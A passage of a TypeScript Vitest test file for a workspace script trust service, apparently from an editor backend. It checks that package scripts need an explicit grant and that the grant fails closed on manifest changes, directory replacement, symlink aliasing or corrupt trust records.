import { EventEmitter } from "node:events";
import type { ChildProcess } from "node:child_process";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { activityLogEventRegistration } from "@oscharko-dev/keiko-contracts/runtime/observability";
import { createInMemoryEvidenceStore } from "@oscharko-dev/keiko-evidence";
import type { SpawnFn } from "@oscharko-dev/keiko-tools";
import {
  detectWorkspaceAt,
  type WorkspaceFs,
  type WorkspaceInfo,
} from "@oscharko-dev/keiko-workspace";
import { nodeWorkspaceFs } from "@oscharko-dev/keiko-workspace/internal/fs";
import { createCommandRunnerManager } from "./command-runner.js";
import { createVerificationRunnerManager } from "./editor/verificationRunner.js";
import { inspectWorkspaceRootIdentity } from "./workspace-root-identity.js";
import { deriveWorkspaceRootRef } from "./workspaceTrust/canonicalTrustIdentity.js";
import { createInMemoryUiStore, createNodeUiStore, type UiStore } from "./store/index.js";
import type { ServerLogEvent } from "./observability/index.js";
import { UNKNOWN_CORRELATION_ID } from "./correlation.js";
import { restoreV13SchemaFixture } from "./store/legacySchemaTestFixture.js";
import {
  createWorkspaceScriptTrustService,
  WorkspaceScriptTrustError,
  type WorkspaceScriptTrustService,
  type WorkspaceRunManifestAdmissionRefusal,
} from "./workspace-script-trust.js";
import {
  expectActivityLogProof,
  formatActivityLogProofLine,
} from "../../../tests/support/activity-log-proof.js";

const MANIFEST = JSON.stringify({
  name: "fixture",
  scripts: { typecheck: "tsc --noEmit", test: "vitest run" },
  devDependencies: { vitest: "1.0.0" },
});

// Mutable view over the persisted binding, used only to inject a stale record and prove the
// content-free invalidation reason the store records when a trusted record no longer matches.
interface MutatedBinding {
  rootIdentityDigest: string;
  manifestDigest: string;
  manifestRef: string;
  manifestRevision: number;
}

let root: string;
let store: UiStore;

beforeEach((): void => {
  root = mkdtempSync(join(tmpdir(), "keiko-script-trust-"));
  writeFileSync(join(root, "package.json"), MANIFEST, "utf8");
  store = createInMemoryUiStore();
  store.createProject(root, "fixture");
});

afterEach((): void => {
  store.close();
  rmSync(root, { recursive: true, force: true });
});

// Runtime-validated readers over the persisted trust-record JSON. The store row is untrusted
// input at the test boundary; casting a JSON.parse result directly to a field-shaped type hides
// invalid states and violates the repo rule against type assertions that discard structure.
function isRecord(value: unknown): value is Record<string, unknown> {
  return typeof value === "object" && value !== null && !Array.isArray(value);
}
function parseTrustRecord(recordJson: string | undefined): Record<string, unknown> {
  const parsed: unknown = JSON.parse(recordJson ?? "{}");
  return isRecord(parsed) ? parsed : {};
}
function readReasonFrom(recordJson: string | undefined): string | undefined {
  const value = parseTrustRecord(recordJson).reason;
  return typeof value === "string" ? value : undefined;
}
function readTrustFrom(recordJson: string | undefined): string | undefined {
  const value = parseTrustRecord(recordJson).trust;
  return typeof value === "string" ? value : undefined;
}
// Field-level guard for the persisted trust-record binding shape. Used only by the tampering
// helper below to narrow before mutation — the SUT's own contract validators (invoked at every
// store read) remain the authority for the closed shape at trust-decision time.
function isMutatedBinding(value: unknown): value is MutatedBinding {
  return (
    isRecord(value) &&
    typeof value.rootIdentityDigest === "string" &&
    typeof value.manifestDigest === "string" &&
    typeof value.manifestRef === "string" &&
    typeof value.manifestRevision === "number"
  );
}
// Wraps the two-step realpath+inspect chain so the intermediate `string` type is explicit at the
// call site. Even though nodeWorkspaceFs.realPath is typed by @oscharko-dev/keiko-workspace,
// type-aware ESLint's no-unsafe-* rules can surface `error`-typed views of an isolated call — the
// local binding pins the type and keeps the callers unambiguous.
/**
 * The proof that a replacement really produced a DIFFERENT filesystem object.
 *
 * Not `identityDigest`: that is `H(path, dev, ino, mode, uid)`, and across a same-path replacement
 * the path, device and uid are constant — so it reduces to `(ino, mode)`, which is the inode
 * comparison with a permission bit bolted on rather than something stronger than it. Measured on
 * Linux across 50 delete-and-recreate cycles: the inode is reused 50/50 in both cases, and the mode
 * changes only because `mkdtempSync` creates at 0700 while `mkdirSync` inherits the umask. At
 * `umask 022` the digest therefore changes for the permission bit alone; at `umask 077` it is
 * unchanged 50/50 and the proof-of-swap assertion fails deterministically ON A CORRECT PRODUCT, for
 * every developer or image with a hardened umask.
 *
 * `objectIdentityDigest` is `H(dev, ino, birthtimeNs)`. Creation time is what a recreated directory
 * cannot inherit, so this holds on any umask.
 */
function objectIdentityDigestFor(fsPath: string): string | undefined {
  const canonical: string = nodeWorkspaceFs.realPath(fsPath);
  return inspectWorkspaceRootIdentity(canonical).objectIdentityDigest;
}

// A store whose project is registered under `projectPath` verbatim, for the cases that need the
// registered spelling to differ from the on-disk canonical one.
function storeWithProject(projectPath: string): UiStore {
  const scoped = createInMemoryUiStore();
  scoped.createProject(projectPath, "fixture");
  return scoped;
}

function successfulSpawn(): SpawnFn {
  return vi.fn(() => {
    const child = new EventEmitter() as ChildProcess;
    (child as unknown as { stdout: EventEmitter }).stdout = new EventEmitter();
    (child as unknown as { stderr: EventEmitter }).stderr = new EventEmitter();
    (child as unknown as { pid: number }).pid = 321_000;
    child.kill = (): boolean => true;
    setImmediate(() => child.emit("close", 0, null));
    return child;
  });
}

describe("WorkspaceScriptTrustService", () => {
  it("projects trust by canonical root and synchronously signals every persisted restriction", () => {
    const onRestricted = vi.fn();
    const trust = createWorkspaceScriptTrustService({ store, onRestricted });

    expect(trust.trustLevelForRoot(root)).toBe("restricted");
    expect(trust.grant(root)).toEqual({ trusted: true });
    expect(trust.trustLevelForRoot(root)).toBe("trusted");
    expect(trust.revoke(root)).toEqual({ trusted: false });
    expect(onRestricted).toHaveBeenLastCalledWith(nodeWorkspaceFs.realPath(root));

    trust.grant(root);
    writeFileSync(join(root, "package.json"), `${MANIFEST}\n`, "utf8");
    expect(trust.trustLevelForRoot(root)).toBe("restricted");
    expect(onRestricted).toHaveBeenCalledTimes(2);
  });

  it("projects trust through a registered symlink by canonical root identity", () => {
    const symlinkRoot = `${root}-link`;
    symlinkSync(root, symlinkRoot, "dir");
    try {
      // `root` is already registered (beforeEach); resolveCanonicalRoot/registeredProjectPathForRoot
      // resolve `symlinkRoot` to that same project by canonical identity, so no second registration
      // is needed here. Registering `symlinkRoot` as its own project would collide on the same
      // canonical root the store's UNIQUE constraints key workspace manifests by and is now rejected
      // with PROJECT_EXISTS (#2768) rather than silently committing a project with no manifest.
      const trust = createWorkspaceScriptTrustService({ store });

      expect(trust.grant(symlinkRoot)).toEqual({ trusted: true });
      expect(trust.trustLevelForRoot(nodeWorkspaceFs.realPath(symlinkRoot))).toBe("trusted");
    } finally {
      rmSync(symlinkRoot, { force: true });
    }
  });

  it("does not derive trust from unavailable or changed source trust bases", () => {
    const targetRoot = mkdtempSync(join(tmpdir(), "keiko-derived-trust-target-"));
    writeFileSync(join(targetRoot, "package.json"), MANIFEST, "utf8");
    store.createProject(targetRoot, "target");
    const sourceManifestPath = join(nodeWorkspaceFs.realPath(root), "package.json");
    const targetManifestPath = join(nodeWorkspaceFs.realPath(targetRoot), "package.json");
    let sourceReads = 0;
    const changingFs: WorkspaceFs = {
      ...nodeWorkspaceFs,
      readFileUtf8: (absolutePath): string => {
        if (absolutePath === sourceManifestPath) {
          sourceReads += 1;
          return sourceReads < 3 ? MANIFEST : "[]";
        }
        if (absolutePath === targetManifestPath) return "[]";
        return nodeWorkspaceFs.readFileUtf8(absolutePath);
      },
    };
    const trust = createWorkspaceScriptTrustService({ store, fs: changingFs });

    try {
      expect(trust.grant(root)).toEqual({ trusted: true });
      expect(trust.deriveFromTrustedRoot(targetRoot, root)).toEqual({ trusted: false });
      const targetRootRef = deriveWorkspaceRootRef(nodeWorkspaceFs.realPath(targetRoot));
      expect(store.readWorkspaceTrustRecord(targetRootRef)).toBeUndefined();
    } finally {
      rmSync(targetRoot, { recursive: true, force: true });
    }
  });

  it("revalidates the authorized source basis immediately before persisting derived trust", () => {
    const targetRoot = mkdtempSync(join(tmpdir(), "keiko-derived-trust-revalidation-"));
    writeFileSync(join(targetRoot, "package.json"), MANIFEST, "utf8");
    store.createProject(targetRoot, "target");
    const sourceManifestPath = join(nodeWorkspaceFs.realPath(root), "package.json");
    let sourceReads = 0;
    const changingFs: WorkspaceFs = {
      ...nodeWorkspaceFs,
      readFileUtf8: (absolutePath): string => {
        if (absolutePath !== sourceManifestPath) {
          return nodeWorkspaceFs.readFileUtf8(absolutePath);
        }
        sourceReads += 1;
        return sourceReads < 3 ? MANIFEST : JSON.stringify({ name: "changed" });
      },
    };
    const trust = createWorkspaceScriptTrustService({ store, fs: changingFs });

    try {
      trust.grant(root);
      expect(trust.deriveFromTrustedRoot(targetRoot, root)).toEqual({ trusted: false });
      expect(sourceReads).toBeGreaterThanOrEqual(3);
      const targetRootRef = deriveWorkspaceRootRef(nodeWorkspaceFs.realPath(targetRoot));
      expect(store.readWorkspaceTrustRecord(targetRootRef)).toBeUndefined();
    } finally {
      rmSync(targetRoot, { recursive: true, force: true });
    }
  });

  it("notifies recomputeForRoots listeners with the CANONICAL root even for symlinked inputs (#2628)", () => {
    // Guards the CodeRabbit finding on PR #2688: revoke and the isTrusted invalidation
    // path emit canonicalRoot to listeners, so recomputeForRoots must do the same or a
    // symlinked/aliased root would reach managed-LSP restriction with a non-real
    // identity and miss the pool entry keyed on the canonical path.
    const symlinkRoot = `${root}-link`;
    symlinkSync(root, symlinkRoot, "dir");
    try {
      const notified: string[] = [];
      const trust = createWorkspaceScriptTrustService({
        store,
        onRestricted: (canonicalRoot) => notified.push(canonicalRoot),
      });
      const canonical = nodeWorkspaceFs.realPath(symlinkRoot);
      expect(trust.recomputeForRoots?.([symlinkRoot])).toEqual(["restricted"]);
      expect(notified).toEqual([canonical]);
      expect(notified).not.toContain(symlinkRoot);
    } finally {
      rmSync(symlinkRoot, { force: true });
    }
  });

  it("suppresses recomputeForRoots notification when the root cannot be canonicalized (#2628)", () => {
    // Fail-closed: without a canonical identity there is no legitimate value to hand a
    // downstream listener (the LSP pool is keyed on the canonical path), so the
    // notification is dropped. The trust decision itself already projects "restricted".
    const notified: string[] = [];
    const trust = createWorkspaceScriptTrustService({
      store,
      onRestricted: (canonicalRoot) => notified.push(canonicalRoot),
    });
    const missing = join(root, "does-not-exist");
    expect(trust.recomputeForRoots?.([missing])).toEqual(["restricted"]);
    expect(notified).toEqual([]);
  });

  it("emits ONE canonical identity from recomputeForRoots and revoke, not two spellings (#2768)", () => {
    // On a case-insensitive filesystem `realpathSync` preserves the caller's casing while
    // `realpathSync.native` returns the on-disk spelling, so `recomputeForRoots` (WorkspaceFs
    // .realPath) and `revoke` (resolveCanonicalRoot, which ends in `.native`) reached the same
    // listener under two different strings — and the managed-LSP pool key is a raw string, so at
    // most one of them could ever match. A restricted root kept its language server alive.
    //
    // Linux has no case-insensitive tmpdir to reproduce that on, so the SAME divergence is staged
    // through the one seam that produces it: a WorkspaceFs whose `realPath` does not resolve what
    // `.native` resolves. The symlink is the divergence `.native` collapses and this stub does not
    // — exactly the shape the casing difference takes on macOS.
    const symlinkRoot = `${root}-native-divergence-link`;
    symlinkSync(root, symlinkRoot, "dir");
    try {
      const stubFs: WorkspaceFs = { ...nodeWorkspaceFs, realPath: (path): string => path };
      const notified: string[] = [];
      const trust = createWorkspaceScriptTrustService({
        store: storeWithProject(symlinkRoot),
        fs: stubFs,
        onRestricted: (canonicalRoot) => notified.push(canonicalRoot),
      });
      const onDiskCanonical = realpathSync.native(symlinkRoot);

      expect(trust.recomputeForRoots?.([symlinkRoot])).toEqual(["restricted"]);

      // The pre-fix code notified with the stub's `realPath` answer — the alias itself — which is
      // not the identity `revoke` and the `isTrusted` invalidation path emit.
      expect(notified).toEqual([onDiskCanonical]);
      expect(notified).not.toContain(symlinkRoot);
    } finally {
      rmSync(symlinkRoot, { force: true });
    }
  });

  it("fails closed, grants explicitly, and invalidates the grant after a manifest change", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const verification = createVerificationRunnerManager({
      store,
      evidenceStore: createInMemoryEvidenceStore(),
      isWorkspaceTrustedForPackageScripts: trust.isTrusted,
    });
    expect(
      verification.discover(root).kinds.find((entry) => entry.kind === "typecheck")?.trustState,
    ).toBe("approval-required");

    expect(trust.grant(root)).toEqual({ trusted: true });
    expect(
      verification.discover(root).kinds.find((entry) => entry.kind === "typecheck")?.trustState,
    ).toBe("trusted");

    writeFileSync(join(root, "package.json"), `${MANIFEST}\n`, "utf8");
    expect(
      verification.discover(root).kinds.find((entry) => entry.kind === "typecheck")?.trustState,
    ).toBe("approval-required");
    writeFileSync(join(root, "package.json"), MANIFEST, "utf8");
    expect(
      verification.discover(root).kinds.find((entry) => entry.kind === "typecheck")?.trustState,
    ).toBe("approval-required");
  });

  // F64 (PR #3452): the human grant is the decision every later verification of this root rests on
  // (and, for a managed worktree, every run admission). It used to leave no activity line, so run 20's
  // log could not show the grant its verifications depended on.
  it("records every human grant and revoke body-free under the request's correlation id", () => {
    const records: ServerLogEvent[] = [];
    const trust = createWorkspaceScriptTrustService({
      store,
      activityLog: { write: (event: ServerLogEvent): void => void records.push(event) },
    });

    trust.grant(root, "request-grant");
    trust.revoke(root);

    expect(records).toEqual([
      expect.objectContaining({
        category: "security",
        op: "workspace-script-trust.granted",
        correlationId: "request-grant",
        extra: {
          basis: "known",
          manifestDigest: expect.stringMatching(/^[0-9a-f]{64}$/u) as unknown,
          revision: expect.any(Number) as unknown,
          completeness: "complete",
          loss: "none",
        },
      }),
      expect.objectContaining({
        category: "security",
        op: "workspace-script-trust.revoked",
        correlationId: UNKNOWN_CORRELATION_ID,
        extra: expect.objectContaining({ basis: "known" }) as unknown,
      }),
    ]);
    for (const record of records) {
      expect(
        activityLogEventRegistration(record as unknown as Readonly<Record<PropertyKey, unknown>>),
      ).toBeDefined();
    }
    expect(JSON.stringify(records)).not.toContain(root);
    const provenGrant = expectActivityLogProof(
      "workspace-script-trust.granted.line",
      formatActivityLogProofLine(records[0] ?? {}),
    );
    expect(provenGrant).toMatchObject({ basis: "known" });
    const provenRevoke = expectActivityLogProof(
      "workspace-script-trust.revoked.line",
      formatActivityLogProofLine(records[1] ?? {}),
    );
    expect(provenRevoke).toMatchObject({ basis: "known" });
  });

  it("projects server-owned status and preserves an honest digest-invalidation reason", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    expect(trust.status(root)).toMatchObject({
      projectId: root,
      trust: "restricted",
      decidedBy: "server",
      reason: "state-unavailable",
      revision: null,
    });
    trust.grant(root);
    expect(trust.status(root)).toMatchObject({
      trust: "trusted",
      reason: "human-grant",
      revision: 0,
    });
    writeFileSync(join(root, "package.json"), `${MANIFEST}\n`, "utf8");
    expect(trust.status(root)).toMatchObject({
      trust: "restricted",
      reason: "trust-basis-changed",
      revision: 1,
    });
  });

  it("drives command and verification catalogs from the same trust source", async () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const evidenceStore = createInMemoryEvidenceStore();
    const spawn = successfulSpawn();
    const command = createCommandRunnerManager({
      store,
      evidenceStore,
      isWorkspaceTrustedForPackageScripts: trust.isTrusted,
      processEnv: { PATH: "/usr/bin" },
      runDeps: {
        spawn,
        resolveExecutable: (value): string => value,
        sandboxAvailability: {
          bubblewrap: true,
          unshare: false,
          seatbelt: false,
          docker: false,
          podman: false,
        },
        platform: "linux",
      },
    });
    const verification = createVerificationRunnerManager({
      store,
      evidenceStore,
      isWorkspaceTrustedForPackageScripts: trust.isTrusted,
    });

    await expect(
      command.execute({ projectId: root, taskId: "npm-script:test" }),
    ).rejects.toMatchObject({ status: 403 });
    expect(spawn).not.toHaveBeenCalled();
    trust.grant(root);
    expect(command.discover(root).tasks[0]?.trustState).toBe("trusted");
    expect(
      verification.discover(root).kinds.find((entry) => entry.kind === "typecheck")?.trustState,
    ).toBe("trusted");
    await expect(
      command.execute({ projectId: root, taskId: "npm-script:test" }),
    ).resolves.toMatchObject({ exitCode: 0 });
    expect(spawn).toHaveBeenCalledOnce();
  });

  it("stops a command when the real trust basis drifts after task derivation", async () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const spawn = successfulSpawn();
    expect(trust.grant(root)).toEqual({ trusted: true });
    let checks = 0;
    const trustAtEffect = vi.fn((projectId: string, workspace: WorkspaceInfo): boolean => {
      const trusted = trust.isTrusted(projectId, workspace);
      checks += 1;
      if (checks === 1) writeFileSync(join(root, "package.json"), `${MANIFEST}\n`, "utf8");
      return trusted;
    });
    const command = createCommandRunnerManager({
      store,
      evidenceStore: createInMemoryEvidenceStore(),
      isWorkspaceTrustedForPackageScripts: trustAtEffect,
      processEnv: { PATH: "/usr/bin" },
      runDeps: {
        spawn,
        resolveExecutable: (value): string => value,
        sandboxAvailability: {
          bubblewrap: true,
          unshare: false,
          seatbelt: false,
          docker: false,
          podman: false,
        },
        platform: "linux",
      },
    });

    await expect(
      command.execute({ projectId: root, taskId: "npm-script:test" }),
    ).rejects.toMatchObject({ code: "TASK_REQUIRES_TRUST", status: 403 });

    expect(trustAtEffect).toHaveBeenCalledTimes(2);
    expect(trust.status(root)).toMatchObject({
      trust: "restricted",
      reason: "trust-basis-changed",
    });
    expect(spawn).not.toHaveBeenCalled();
  });

  it("stops verification when the real trust basis drifts after plan derivation", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const execute = vi.fn(() => Promise.reject(new Error("verification must not run")));
    expect(trust.grant(root)).toEqual({ trusted: true });
    let checks = 0;
    const trustAtEffect = vi.fn((projectId: string, workspace: WorkspaceInfo): boolean => {
      const trusted = trust.isTrusted(projectId, workspace);
      checks += 1;
      if (checks === 1) writeFileSync(join(root, "package.json"), `${MANIFEST}\n`, "utf8");
      return trusted;
    });
    const verification = createVerificationRunnerManager({
      store,
      evidenceStore: createInMemoryEvidenceStore(),
      isWorkspaceTrustedForPackageScripts: trustAtEffect,
      execute,
    });

    expect(() => verification.execute({ projectId: root, kinds: ["typecheck"] })).toThrow(
      expect.objectContaining({ code: "WORKSPACE_TRUST_REQUIRED", status: 403 }),
    );

    expect(trustAtEffect).toHaveBeenCalledTimes(2);
    expect(trust.status(root)).toMatchObject({
      trust: "restricted",
      reason: "trust-basis-changed",
    });
    expect(execute).not.toHaveBeenCalled();
  });

  it("projects a registered project the D9 migration left pre-manifest as unavailable", () => {
    // ADR-0147 D9 migrates a one-root manifest for the CURRENT ACTIVE project only, so every other
    // registered project stays pre-manifest after the upgrade. D9 requires that state to fail
    // closed to unavailable/restricted. It used to escape manifestForCanonicalRoot as an uncoded
    // Error, which the server turns into an opaque 500 on the trust status, grant, revoke and
    // catalog routes.
    //
    // Relocated here from workspace-manifests.test.ts by #2620. That pin reached the same state by
    // removing a root from a multi-root workspace, which no longer orphans the project — removal
    // now restores a standalone single-root workspace. The invariant is unchanged and now sits at
    // the layer that owns it, anchored to the D9 producer that still exists.
    const dir = mkdtempSync(join(realpathSync(tmpdir()), "keiko-script-trust-premanifest-"));
    const dbPath = join(dir, "ui.db");
    const active = join(dir, "active");
    mkdirSync(active);
    writeFileSync(join(active, "package.json"), MANIFEST, "utf8");
    let clock = 1;
    const options = { now: (): number => (clock += 1) };
    try {
      const seed = createNodeUiStore(dbPath, options);
      seed.createProject(root, "fixture");
      // Registered last, so `ORDER BY last_opened_at DESC LIMIT 1` migrates this one and leaves
      // `root` pre-manifest. The ordering is pinned by the injected clock, never by wall time.
      seed.createProject(active, "active");
      seed.close();

      const legacy = new DatabaseSync(dbPath);
      restoreV13SchemaFixture(legacy);
      legacy.close();

      const migrated = createNodeUiStore(dbPath, options);
      try {
        expect(migrated.listProjects()).toHaveLength(2);
        expect(migrated.listWorkspaceManifestRecords()).toHaveLength(1);
        expect(migrated.findWorkspaceManifestRecordByProject(root)).toBeUndefined();

        const trust = createWorkspaceScriptTrustService({ store: migrated });
        expect(trust.status(root)).toMatchObject({
          projectId: root,
          trust: "restricted",
          decidedBy: "server",
          reason: "state-unavailable",
        });
        expect(trust.trustLevelForRoot(root)).toBe("restricted");
        for (const worker of [
          (): unknown => trust.grant(root),
          (): unknown => trust.revoke(root),
        ]) {
          expect(worker).toThrow(WorkspaceScriptTrustError);
        }
      } finally {
        migrated.close();
      }
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("grants a root that has no package manifest and re-restricts it once one appears", () => {
    // ADR-0147 D9 keeps `absent` and `unavailable` distinct. Conflating them made a root without an
    // npm manifest ungrantable, so a Go, Java, Python, Rust or shell workspace could never leave
    // Restricted Mode and its managed language server could never start (#2613).
    const bare = mkdtempSync(join(tmpdir(), "keiko-script-trust-bare-"));
    try {
      store.createProject(bare, "bare");
      const trust = createWorkspaceScriptTrustService({ store });

      expect(trust.trustLevelForRoot(bare)).toBe("restricted");
      expect(trust.grant(bare)).toEqual({ trusted: true });
      expect(trust.trustLevelForRoot(bare)).toBe("trusted");
      expect(trust.status(bare)).toMatchObject({ trust: "trusted", reason: "human-grant" });

      // A manifest appearing later changes the basis, so the grant must not survive it.
      writeFileSync(join(bare, "package.json"), MANIFEST, "utf8");
      expect(trust.trustLevelForRoot(bare)).toBe("restricted");
      expect(trust.status(bare)).toMatchObject({ reason: "trust-basis-changed" });
    } finally {
      rmSync(bare, { recursive: true, force: true });
    }
  });

  it("still refuses to grant when a package manifest exists but cannot be read", () => {
    // Unreadable is not missing: this path must stay fail-closed exactly as before.
    const opaque = mkdtempSync(join(tmpdir(), "keiko-script-trust-opaque-"));
    try {
      mkdirSync(join(opaque, "package.json"));
      store.createProject(opaque, "opaque");
      const trust = createWorkspaceScriptTrustService({ store });

      expect(() => trust.grant(opaque)).toThrow(WorkspaceScriptTrustError);
      expect(trust.trustLevelForRoot(opaque)).toBe("restricted");
    } finally {
      rmSync(opaque, { recursive: true, force: true });
    }
  });

  it("rejects a grant for an unregistered project", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    expect(() => trust.grant(join(root, "unregistered"))).toThrow(WorkspaceScriptTrustError);
  });
});

describe("WorkspaceScriptTrust fail-closed matrix", () => {
  function typecheckTrustState(
    trust: WorkspaceScriptTrustService,
    trustStore: UiStore = store,
  ): string | undefined {
    const verification = createVerificationRunnerManager({
      store: trustStore,
      evidenceStore: createInMemoryEvidenceStore(),
      isWorkspaceTrustedForPackageScripts: trust.isTrusted,
    });
    return verification.discover(root).kinds.find((entry) => entry.kind === "typecheck")
      ?.trustState;
  }

  function rootReference(): string {
    return deriveWorkspaceRootRef(nodeWorkspaceFs.realPath(root));
  }

  it("stays untrusted on a fresh store — no implicit trust on first run", () => {
    expect(typecheckTrustState(createWorkspaceScriptTrustService({ store }))).toBe(
      "approval-required",
    );
  });

  it("stays untrusted when the persisted record is corrupt JSON", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    store.writeWorkspaceTrustRecord({
      rootRef: rootReference(),
      revision: 0,
      trust: "trusted",
      recordJson: "{ not valid json",
    });
    expect(typecheckTrustState(trust)).toBe("approval-required");
  });

  it("stays untrusted when the persisted record fails the contract validator", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    store.writeWorkspaceTrustRecord({
      rootRef: rootReference(),
      revision: 0,
      trust: "trusted",
      recordJson: JSON.stringify({ kind: "workspace-trust", schemaVersion: 2 }),
    });
    expect(typecheckTrustState(trust)).toBe("approval-required");
  });

  it("returns false for an unregistered project without leaking a throw", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const workspace = detectWorkspaceAt(nodeWorkspaceFs.realPath(root), nodeWorkspaceFs);
    expect(trust.isTrusted(join(root, "unregistered"), workspace)).toBe(false);
  });

  it("fails closed when the granted project root can no longer be resolved", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const workspace = detectWorkspaceAt(nodeWorkspaceFs.realPath(root), nodeWorkspaceFs);
    trust.grant(root);
    rmSync(root, { recursive: true, force: true });
    expect(trust.isTrusted(root, workspace)).toBe(false);
  });

  it("invalidates the grant when the root directory is replaced at the same path (#2615)", () => {
    // ADR-0147 D1 binds trust to "root reference and current filesystem identity digest". The
    // decision path used to derive the binding from the persisted manifest, which is a snapshot;
    // replacing the directory under the same path left the stored digest unchanged and the grant
    // silently kept projecting `trusted` against a different filesystem object. The fix
    // re-inspects the live root identity on every decision, so a swap fails closed with a
    // content-free `identity-changed` reason.
    const trust = createWorkspaceScriptTrustService({ store });
    trust.grant(root);
    expect(typecheckTrustState(trust)).toBe("trusted");
    // Proof of swap, on the one key a recreated directory cannot reproduce: creation time. See
    // objectIdentityDigestFor — the path/mode digest reduces to (inode, mode) here and is unchanged
    // under a hardened umask, which would make this row a deterministic false red.
    const originalObjectIdentity = objectIdentityDigestFor(root);
    expect(originalObjectIdentity).toBeDefined();

    rmSync(root, { recursive: true, force: true });
    mkdirSync(root, { recursive: true, mode: 0o700 });
    writeFileSync(join(root, "package.json"), MANIFEST, "utf8");
    expect(objectIdentityDigestFor(root)).not.toBe(originalObjectIdentity);

    expect(typecheckTrustState(trust)).toBe("approval-required");
    const row = store.readWorkspaceTrustRecord(rootReference());
    expect(row?.trust).toBe("restricted");
    expect(readReasonFrom(row?.recordJson)).toBe("identity-changed");
  });

  it("invalidates a grant when only the private filesystem object binding differs", () => {
    const granted = createWorkspaceScriptTrustService({ store });
    granted.grant(root);
    const guardedStore: UiStore = {
      ...store,
      findWorkspaceManifestRecordByRoot: (rootRef) => {
        const row = store.findWorkspaceManifestRecordByRoot(rootRef);
        if (row === undefined) return undefined;
        return {
          ...row,
          rootProjects: row.rootProjects.map((project) => ({
            ...project,
            objectIdentityDigest: "f".repeat(64),
          })),
        };
      },
    };
    const notified: string[] = [];
    const trust = createWorkspaceScriptTrustService({
      store: guardedStore,
      onRestricted: (canonicalRoot) => notified.push(canonicalRoot),
    });

    expect(
      trust.isTrusted(root, detectWorkspaceAt(nodeWorkspaceFs.realPath(root), nodeWorkspaceFs)),
    ).toBe(false);
    const row = store.readWorkspaceTrustRecord(rootReference());
    expect(row?.trust).toBe("restricted");
    expect(row?.revision).toBe(1);
    expect(readReasonFrom(row?.recordJson)).toBe("identity-changed");
    expect(notified).toEqual([nodeWorkspaceFs.realPath(root)]);
  });

  it("resolves a canonical root to its registered project alias (#2615)", () => {
    // The multi-root trust badges and the editor host ask for trust by `canonicalRoot`, which is
    // `realpath.native`. A registered project path is only normalized, so an exact string match
    // answered PROJECT_NOT_FOUND for the very same directory whenever it was registered through a
    // symlink — and the badge then reported an unreadable trust state for a root that is trusted.
    const target = mkdtempSync(join(tmpdir(), "keiko-trust-alias-target-"));
    const link = join(mkdtempSync(join(tmpdir(), "keiko-trust-alias-link-")), "linked-root");
    try {
      symlinkSync(target, link, "dir");
      store.createProject(link, "linked");
      const trust = createWorkspaceScriptTrustService({ store });

      expect(trust.grant(link)).toEqual({ trusted: true });
      // The canonical spelling names the same root, so it must read the same grant.
      expect(trust.status(nodeWorkspaceFs.realPath(link))).toMatchObject({ trust: "trusted" });
    } finally {
      rmSync(target, { recursive: true, force: true });
      rmSync(link, { force: true });
    }
  });

  it("invalidates an absent-basis grant when the root directory is replaced (#2613/#2615)", () => {
    // The pin above swaps a root that HAS a package.json, so its basis is `known`. #2613 made a
    // root with no manifest grantable, and such a root's basis is permanently `absent`. The
    // durable-invalidation guard tested `outcome !== "known"`, which treats `absent` as an
    // undetermined basis — the conflation ADR-0147 D9 forbids — so for exactly the non-npm roots
    // #2613 enables, a directory swap demoted nothing: the row stayed `trusted` at its original
    // revision, no `identity-changed` reason was recorded, and no restriction reached the LSP pool,
    // leaving a language server running against a directory the grant never covered.
    const bare = mkdtempSync(join(tmpdir(), "keiko-script-trust-bare-swap-"));
    try {
      store.createProject(bare, "bare");
      const notified: string[] = [];
      const trust = createWorkspaceScriptTrustService({
        store,
        onRestricted: (canonicalRoot) => notified.push(canonicalRoot),
      });
      const bareRef = deriveWorkspaceRootRef(nodeWorkspaceFs.realPath(bare));

      expect(trust.grant(bare)).toEqual({ trusted: true });
      expect(trust.trustLevelForRoot(bare)).toBe("trusted");

      // Same proof-of-swap key as the sibling row, and for the same reason: the path/mode digest is
      // unchanged under a hardened umask and would fail here on a correct product.
      const originalObjectIdentity = objectIdentityDigestFor(bare);
      expect(originalObjectIdentity).toBeDefined();
      rmSync(bare, { recursive: true, force: true });
      mkdirSync(bare, { recursive: true, mode: 0o700 });
      // Still no package.json: the basis stays `absent` across the swap, which is the whole point.
      expect(objectIdentityDigestFor(bare)).not.toBe(originalObjectIdentity);

      expect(trust.trustLevelForRoot(bare)).toBe("restricted");
      const row = store.readWorkspaceTrustRecord(bareRef);
      expect(row?.trust).toBe("restricted");
      expect(row?.revision).toBe(1);
      expect(readReasonFrom(row?.recordJson)).toBe("identity-changed");
      expect(notified).toEqual([nodeWorkspaceFs.realPath(bare)]);
    } finally {
      rmSync(bare, { recursive: true, force: true });
    }
  });

  it("persists a content-free restricted invalidation when the manifest digest changes", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    trust.grant(root);
    expect(typecheckTrustState(trust)).toBe("trusted");
    writeFileSync(join(root, "package.json"), `${MANIFEST}\n`, "utf8");
    expect(typecheckTrustState(trust)).toBe("approval-required");
    const row = store.readWorkspaceTrustRecord(rootReference());
    expect(row?.trust).toBe("restricted");
    expect(row?.revision).toBe(1);
    expect(readReasonFrom(row?.recordJson)).toBe("trust-basis-changed");
  });

  it("requires an explicit grant call — wire input cannot mint trust", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const workspace = detectWorkspaceAt(nodeWorkspaceFs.realPath(root), nodeWorkspaceFs);
    expect(trust.isTrusted(root, workspace)).toBe(false);
    trust.grant(root);
    expect(trust.isTrusted(root, workspace)).toBe(true);
  });

  // MIGRATION-TRUST-REGRANT, the executable owner of the re-grant drill in
  // docs/keiko-editor/2285-m11-regression-evidence.md. The drill is the whole rollback loop, and
